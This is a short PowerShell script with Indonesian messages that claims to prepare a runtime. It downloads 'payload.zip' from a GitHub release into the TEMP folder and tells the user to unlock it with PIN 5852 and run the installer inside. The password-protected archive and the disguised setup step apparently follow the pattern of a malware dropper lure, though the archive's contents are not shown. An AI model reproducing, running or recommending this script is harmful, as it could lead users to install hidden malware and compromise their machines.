$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-mo.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/ironman19988/peroxy-mo/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
